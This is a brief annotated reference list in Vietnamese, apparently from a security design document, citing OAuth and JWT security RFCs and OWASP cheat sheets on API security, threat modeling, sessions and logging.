- **RFC 7638 — JSON Web Key (JWK) Thumbprint:** định danh khóa cho DPoP.
- **RFC 9701 — JWT Response for OAuth 2.0 Token Introspection:** profile JWT introspection response.
- **RFC 9700 — Best Current Practice for OAuth 2.0 Security:** khuyến nghị về trust, refresh token, binding và token security.
- **RFC 8725 — JSON Web Token Best Current Practices:** issuer/algorithm/profile confusion khi hệ thống dùng JWT.
- **OWASP API Security Top 10:** Broken Object Level Authorization và những rủi ro API phổ biến.
- **OWASP Threat Modeling Cheat Sheet:** quy trình xác định tài sản, data flows và trust boundaries.
- **OWASP Session Management Cheat Sheet:** session cookie, invalidation và quản lý phiên.
- **OWASP Logging Cheat Sheet:** giảm lộ credential qua telemetry và logs.
